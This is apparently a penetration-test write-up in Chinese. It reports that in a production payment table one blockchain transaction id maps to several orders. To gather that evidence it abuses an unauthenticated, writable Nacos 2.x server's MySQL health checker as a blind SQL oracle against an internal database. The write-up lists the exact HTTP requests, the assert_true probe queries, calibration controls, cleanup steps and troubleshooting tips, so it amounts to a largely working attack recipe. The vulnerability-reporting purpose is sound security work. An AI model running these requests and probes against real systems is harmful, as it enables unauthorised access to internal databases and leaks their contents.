# 生产支付库「一 txid 一订单」不变量只读实证（Doris × Nacos 盲 oracle）

## 0. 结论
`lianfu_pay.pay_order`（生产分析库）中：
- 存在同一 `txid` 值出现在 **>1 笔订单**；
- 至少一组重复 `txid` 的订单 **`uamount` 不同**。

机理来源：会员充值建单的「唯一金额锁」按 **2 位 HALF_UP** 取整（200.4349 / 200.4351 分别取 200.43 / 200.44），而落库 `uamount` 按 **3 位**（两侧均为 200.435），于是两笔不同建单可共享同一 `uamount`；链上到账后 watcher 以金额/`uamount` 匹配订单时出现归属歧义/重复匹配。
→ 『一笔链上交易只对应一笔订单』的归属不变量在生产数据里已被击穿，属结构性资金风险。
→ **本轮未取订单号/金额，「余额是否实际增加」未验证**，报告须标明该取证边界。

## 1. 前置条件
1. 一个未开鉴权的 Nacos 2.x（本例 `/nacos/v1/ns/**` 匿名可写，auth_enabled=false）。
2. 一个只读 DB 账号，以及目标 MySQL/Doris 的 ip:port。
3. Nacos 宿主到 DB 网络可达（健康检查由 Nacos 服务端发起，不是执行机发起）。

## 2. 开关通道（校准，先做）
```http
POST /nacos/v1/ns/instance?serviceName=<rand>&ip=<db_ip>&port=<db_port>&ephemeral=false&clusterName=DEFAULT

PUT /nacos/v1/ns/cluster?serviceName=<rand>&clusterName=DEFAULT&checkPort=<db_port>&useInstancePort4Check=true&healthChecker=<urlencode {"type":"MYSQL","user":"<u>","pwd":"<REDACTED>","cmd":"select * from <db>.zz_no_such_table_0000"}>

GET /nacos/v1/ns/catalog/instances?serviceName=<rand>&clusterName=DEFAULT&pageNo=1&pageSize=10
```
- 期望 `"healthy":false` —— 证明「SQL 异常 → unhealthy」，通道有判别力。
- 负对照：`cmd=SELECT assert_true((SELECT COUNT(*) FROM <db>.pay_order) < 0)` → 应 `false`，排除恒真假阳性。
- 必真对照：`cmd=SELECT assert_true(1=1)` → 应 `true`，证明 true 分支可控。
- 每换一次条件用**全新 service 名**；读状态前等 25~40s。

## 3. 探针（每步一条新 service，串行）
```sql
-- P1：表中确有非空 txid
SELECT assert_true((SELECT COUNT(*) FROM lianfu_pay.pay_order
                    WHERE txid IS NOT NULL AND txid <> '') > 0)
-- → healthy=true

-- P2（核心）：存在同一 txid 值对应多笔订单
SELECT assert_true((SELECT COUNT(*) FROM (
    SELECT txid FROM lianfu_pay.pay_order
    WHERE txid IS NOT NULL AND txid <> ''
    GROUP BY txid HAVING COUNT(*) > 1) t) > 0)
-- → healthy=true

-- P3：重复组内 uamount 不一致（2 位锁 vs 3 位落库的碰撞后果）
SELECT assert_true((SELECT COUNT(*) FROM (
    SELECT txid FROM lianfu_pay.pay_order
    WHERE txid IS NOT NULL AND txid <> ''
    GROUP BY txid HAVING COUNT(*) > 1 AND COUNT(DISTINCT uamount) > 1) t) > 0)
-- → healthy=true
```
未做项：`status` 列存在性探针返回 unhealthy（列不存在），故重复组的状态一致性未判定。

## 4. 判据汇总
| 观察 | 含义 |
|---|---|
| unhealthy（查不存在表） | SQL 异常能判 unhealthy，通道有效 |
| unhealthy（必假条件） | 无恒真假阳性 |
| healthy（必真条件） | true 分支可控 |
| healthy（P2 / P3） | 数据不变量被击穿成立 |

## 5. 清理（必做）
```http
DELETE /nacos/v1/ns/instance?serviceName=<rand>&ip=<db_ip>&port=<db_port>&ephemeral=false&clusterName=DEFAULT
DELETE /nacos/v1/ns/service?serviceName=<rand>&groupName=DEFAULT_GROUP&namespaceId=public
```
回读 `GET /nacos/v1/ns/catalog/services?...` 并 `grep -c '<rand 前缀>'` 应为 0，否则检查器会周期性反复执行 SQL。

## 6. 失败常见原因
- 读太早：首判 15~25s，早读得到默认 `healthy=true` = 假阳性。
- 换凭据/换 ip:port 却复用 service 名：Nacos 连接池按 `service:cluster:ip:port` 缓存，旧连接不重建。
- 只改 checkPort：该参数被忽略，实际只用 instance 的 ip:port。
- 用「返回空结果集」表达 false：空集不算 SQLException，必须走异常分支（`assert_true` / `IF(...,1,(SELECT 1 UNION SELECT 2))`）。